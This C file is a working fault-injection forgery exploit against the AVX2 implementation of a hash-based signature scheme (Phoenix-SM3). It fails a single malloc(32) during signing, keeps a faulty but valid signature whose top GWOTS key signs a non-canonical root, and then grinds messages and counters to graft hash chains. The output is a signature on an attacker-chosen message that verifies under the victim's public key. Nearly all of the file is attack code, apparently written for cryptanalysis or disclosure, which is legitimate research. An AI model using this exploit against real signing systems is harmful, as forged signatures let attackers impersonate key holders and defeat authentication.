/* Grafting forgery from one signature made while a 32-byte allocation in
   pseudoXOFx4_avx2_aligned fails (Phoenix-SM3-*-avx2).  Build with the AVX2
   sources except sign.c and gwots.c, which are included here for their
   static helpers, and with -Wl,--wrap=malloc. */
#include "sign.c"
#include "gwots.c"
#include <stdio.h>
#include <math.h>
#include "SIG_AlgorithmInstance.h"
#include "drng.h"

DRNG_ctx drng_algorithm;
void *__real_malloc(size_t);
static long armed = 0, fail_at = -1, seen32 = 0;
void *__wrap_malloc(size_t n)
{
    if (armed && n == 32 && seen32++ == fail_at) return NULL;
    return __real_malloc(n);
}

#define LAYER_BYTES (SPX_GWOTS_BYTES + SPX_TREE_HEIGHT * SPX_N + COUNTER_SIZE)

/* Run verification up to the top layer: the message the top GWOTS signs, the top
   key-pair index, and the offset of the top layer in the signature. */
static int top_info(const uint8_t *sig, size_t siglen, const uint8_t *m, size_t mlen,
                    const uint8_t *pk, unsigned char *msg_out, uint32_t *kp_out, size_t *off_out)
{
    spx_ctx ctx;
    unsigned char mhash[SPX_TFORS_MSG_BYTES], gwots_pk[SPX_GWOTS_BYTES];
    unsigned char root[SPX_TFORS_PK_BYTES], leaf[SPX_N], *mtmp;
    uint64_t tree; uint32_t idx_leaf, i;
    uint32_t indices[SPX_TFORS_K];
    uint32_t gwots_addr[8] = {0}, tree_addr[8] = {0}, gwots_pk_addr[8] = {0};
    const uint8_t *s0 = sig;
    size_t tfors_siglen;
    (void)siglen;
    memcpy(ctx.pub_seed, pk, SPX_N);
    initialize_hash_function(&ctx);
    set_type(gwots_addr, SPX_ADDR_TYPE_GWOTS);
    set_type(tree_addr, SPX_ADDR_TYPE_HASHTREE);
    set_type(gwots_pk_addr, SPX_ADDR_TYPE_GWOTSPK);
    mtmp = alloc_message_buffer(m, mlen);
    ull_to_bytes(mtmp + mlen, COUNTER_SIZE, get_fors_counter(sig));
    hash_message(mhash, &tree, &idx_leaf, sig, pk, mtmp, mlen + COUNTER_SIZE, &ctx);
    free(mtmp);
    sig += SPX_N + COUNTER_SIZE;
    tfors_siglen = (size_t)bytes_to_ull(sig, 2);
    sig += 2;
    message_to_indices(indices, mhash, &ctx);
    set_tree_addr(gwots_addr, tree);
    set_keypair_addr(gwots_addr, idx_leaf);
    tfors_pk_from_sig(root, sig, mhash, &ctx, gwots_addr);
    sig += tfors_siglen;
    for (i = 0; i < SPX_D - 1; i++) {
        set_layer_addr(tree_addr, i);
        set_tree_addr(tree_addr, tree);
        copy_subtree_addr(gwots_addr, tree_addr);
        set_keypair_addr(gwots_addr, idx_leaf);
        copy_keypair_addr(gwots_pk_addr, gwots_addr);
        gwots_pk_from_sig(gwots_pk, sig, root, &ctx, gwots_addr, get_gwots_counter(sig));
        sig += SPX_GWOTS_BYTES;
        thash(leaf, gwots_pk, SPX_GWOTS_LEN, &ctx, gwots_pk_addr);
        compute_root(root, leaf, idx_leaf, 0, sig, SPX_TREE_HEIGHT, &ctx, tree_addr);
        sig += SPX_TREE_HEIGHT * SPX_N + COUNTER_SIZE;
        idx_leaf = (tree & ((1 << SPX_TREE_HEIGHT) - 1));
        tree = tree >> SPX_TREE_HEIGHT;
    }
    memcpy(msg_out, root, SPX_N);
    *kp_out = idx_leaf;
    *off_out = (size_t)(sig - s0);
    return 0;
}

/* GWOTS+C encoding (message digits and checksum offset) of msg under counter ctr at the top layer. */
static unsigned char bm[SPX_N];
static uint32_t bm_kp = 0xffffffffu;
static int encode(unsigned int *len, const unsigned char *msg, uint32_t kp, uint32_t ctr, const spx_ctx *ctx)
{
    uint32_t a[8] = {0};
    unsigned char digest[SPX_N];
    int csum;
    set_layer_addr(a, SPX_D - 1);
    set_tree_addr(a, 0);
    set_keypair_addr(a, kp);
    set_type(a, SPX_ADDR_TYPE_COMPRESS_GWOTS);
    if (kp != bm_kp) { thash_init_bitmask(bm, 1, ctx, a); bm_kp = kp; }
    ull_to_bytes(((unsigned char *)a) + SPX_OFFSET_COUNTER, COUNTER_SIZE, ctr);
    thash_fin(digest, msg, 1, ctx, a, bm);
    memset(len, 0, SPX_GWOTS_LEN * sizeof *len);
    csum = chain_lengths(len, digest);
    if (csum < GWOTS_SUM_BASE || csum > GWOTS_SUM_BASE + GWOTS_SUM_RANGE) return -1;
    len[SPX_GWOTS_LEN1] = (unsigned int)(csum - GWOTS_SUM_BASE);
    return 0;
}

static uint32_t width(uint32_t i)
{
    return i < SPX_GWOTS_W1_LEN ? SPX_GWOTS_W1 : i < SPX_GWOTS_LEN1 ? SPX_GWOTS_W2 : SPX_GWOTS_CHECKSUM_W;
}

/* log2 of P[random encoding dominates min(a, b) and its checksum offset is >= min offset]. */
static double graft_log2p(const unsigned int *a, const unsigned int *b)
{
    static double d[2][SPX_GWOTS_LEN * 64 + 1];
    int cur = 0, maxc = 0, c;
    uint32_t i, x, w, mi;
    double s = 0;
    memset(d, 0, sizeof d);
    d[0][0] = 1.0;
    for (i = 0; i < SPX_GWOTS_LEN1; i++) {
        w = width(i); mi = a[i] < b[i] ? a[i] : b[i];
        memset(d[cur ^ 1], 0, sizeof d[0]);
        for (c = 0; c <= maxc; c++)
            if (d[cur][c] != 0)
                for (x = mi; x < w; x++) d[cur ^ 1][c + (int)(w - 1 - x)] += d[cur][c] / w;
        maxc += (int)w - 1; cur ^= 1;
    }
    mi = a[SPX_GWOTS_LEN1] < b[SPX_GWOTS_LEN1] ? a[SPX_GWOTS_LEN1] : b[SPX_GWOTS_LEN1];
    for (c = GWOTS_SUM_BASE + (int)mi; c <= GWOTS_SUM_BASE + GWOTS_SUM_RANGE && c <= maxc; c++) s += d[cur][c];
    return s > 0 ? log2(s) : -999;
}

int main(int argc, char **argv)
{
    unsigned char seed[64], msg[32] = "message signed by the victim...";
    unsigned char pk[SPX_PK_BYTES], sk[SPX_SK_BYTES], skA[SPX_SK_BYTES];
    static unsigned char sA[SPX_BYTES + 64], sB[SPX_BYTES + 64], sF[SPX_BYTES + 64];
    unsigned char rA[SPX_N], rB[SPX_N], rF[SPX_N], fmsg[40];
    unsigned int aA[SPX_GWOTS_LEN], aB[SPX_GWOTS_LEN], aF[SPX_GWOTS_LEN];
    size_t lA, lB, lF, tf, oA, oB, oF, i;
    uint32_t kA, kB, kF, cA, cB, ctr;
    long total, p, tries, signs = 0;
    spx_ctx ctx;
    DRNG_ctx saved;
    unsigned long long trials = 0;

    setvbuf(stdout, NULL, _IONBF, 0);
    for (i = 0; i < 64; i++) seed[i] = (unsigned char)(7 * i + 3);
    init_random_number(&drng_algorithm, seed, 64);
    crypto_sign_keypair(pk, sk);
    memcpy(ctx.pub_seed, pk, SPX_N);
    initialize_hash_function(&ctx);

    /* 1. Honest signature A, then the same signing call with one failed allocation. */
    saved = drng_algorithm;
    armed = 1; seen32 = 0; fail_at = -1;
    crypto_sign_signature(sA, &lA, &tf, msg, sizeof msg, sk);
    armed = 0; total = seen32;
    printf("honest signature: verify=%d, %ld malloc(32) calls\n",
           crypto_sign_verify(sA, lA, msg, sizeof msg, pk), total);
    top_info(sA, lA, msg, sizeof msg, pk, rA, &kA, &oA);
    /* Scan allocation positions [lo, hi) with stride st; keep the usable fault whose
       grafting search is cheapest.  A usable fault leaves a valid signature in which the
       top GWOTS key signs a root other than the canonical one. */
    {
        long lo = argc > 1 ? atol(argv[1]) : 0, hi = argc > 2 ? atol(argv[2]) : total;
        long st = argc > 3 ? atol(argv[3]) : 1, best = -1, usable = 0, scanned = 0;
        double bestp = -1e9, lp;
        for (p = lo; p < hi && p < total; p += st) {
            scanned++;
            drng_algorithm = saved;
            armed = 1; seen32 = 0; fail_at = p;
            crypto_sign_signature(sB, &lB, &tf, msg, sizeof msg, sk);
            armed = 0;
            top_info(sB, lB, msg, sizeof msg, pk, rB, &kB, &oB);
            if (kB != kA || !memcmp(rA, rB, SPX_N) || crypto_sign_verify(sB, lB, msg, sizeof msg, pk)) continue;
            cA = get_gwots_counter(sA + oA); cB = get_gwots_counter(sB + oB);
            if (encode(aA, rA, kA, cA, &ctx) || encode(aB, rB, kB, cB, &ctx)) continue;
            usable++;
            lp = graft_log2p(aA, aB);
            if (argc > 4) printf("  fault %ld: usable, log2 per-trial success %.1f\n", p, lp);
            if (lp > bestp) { bestp = lp; best = p; }
        }
        printf("scanned %ld single-allocation failures in [%ld, %ld): %ld leave a valid signature whose top GWOTS key signs a non-canonical root\n",
               scanned, lo, hi, usable);
        if (best < 0) { printf("no usable fault\n"); return 1; }
        p = best;
        drng_algorithm = saved;
        armed = 1; seen32 = 0; fail_at = p;
        crypto_sign_signature(sB, &lB, &tf, msg, sizeof msg, sk);
        armed = 0;
        top_info(sB, lB, msg, sizeof msg, pk, rB, &kB, &oB);
        cB = get_gwots_counter(sB + oB);
        encode(aB, rB, kB, cB, &ctx);
        printf("chosen fault: allocation %ld of %ld; faulty signature verify=%d; per-trial success 2^%.1f\n",
               p, total, crypto_sign_verify(sB, lB, msg, sizeof msg, pk), bestp);
        if (argc > 4) return 0;          /* scan only */
    }

    /* 2. Attacker: own SK.seed below the top layer; grind the message until it uses top key kA. */
    memcpy(skA, sk, SPX_SK_BYTES);
    for (i = 0; i < 2 * SPX_N; i++) skA[i] ^= 0xa5;          /* attacker's SK.seed and SK.prf */
    for (tries = 0; ; tries++) {
        snprintf((char *)fmsg, sizeof fmsg, "forged message %ld", tries);
        crypto_sign_signature(sF, &lF, &tf, fmsg, strlen((char *)fmsg), skA);
        signs++;
        top_info(sF, lF, fmsg, strlen((char *)fmsg), pk, rF, &kF, &oF);
        if (kF != kA) continue;
        /* 3. Counter search: encoding must dominate the minimum of the two observed encodings. */
        for (ctr = 1; ctr < (1u << 28); ctr++) {
            int ok = 1;
            trials++;
            if (encode(aF, rF, kF, ctr, &ctx)) continue;
            for (i = 0; i < SPX_GWOTS_LEN && ok; i++)
                ok = aF[i] >= (aA[i] < aB[i] ? aA[i] : aB[i]);
            if (ok) break;
        }
        if (ctr < (1u << 28)) break;
    }
    printf("attacker signed %ld own messages to hit top key %u; %llu counter trials\n", signs, kA, trials);
    printf("attacker's own signature before grafting: verify=%d\n",
           crypto_sign_verify(sF, lF, fmsg, strlen((char *)fmsg), pk));

    /* 4. Forge the top GWOTS signature from the lower of the two chain values. */
    {
        uint32_t a[8] = {0};
        unsigned char *dst = sF + oF;
        set_layer_addr(a, SPX_D - 1);
        set_tree_addr(a, 0);
        set_keypair_addr(a, kF);
        set_type(a, SPX_ADDR_TYPE_GWOTS);
        for (i = 0; i < SPX_GWOTS_LEN; i++) {
            const unsigned char *src = aA[i] <= aB[i] ? sA + oA : sB + oB;
            unsigned int from = aA[i] <= aB[i] ? aA[i] : aB[i];
            set_chain_addr(a, (uint32_t)i);
            gen_chain(dst + i * SPX_N, src + i * SPX_N, from, aF[i] - from, &ctx, a, width((uint32_t)i));
        }
        memcpy(dst + SPX_GWOTS_BYTES, sA + oA + SPX_GWOTS_BYTES, SPX_TREE_HEIGHT * SPX_N);
        save_gwots_counter(ctr, dst);
    }
    printf("forged signature on \"%s\": verify=%d; same signature on the victim's message: verify=%d\n",
           (char *)fmsg, crypto_sign_verify(sF, lF, fmsg, strlen((char *)fmsg), pk),
           crypto_sign_verify(sF, lF, msg, sizeof msg, pk));
    return 0;
}
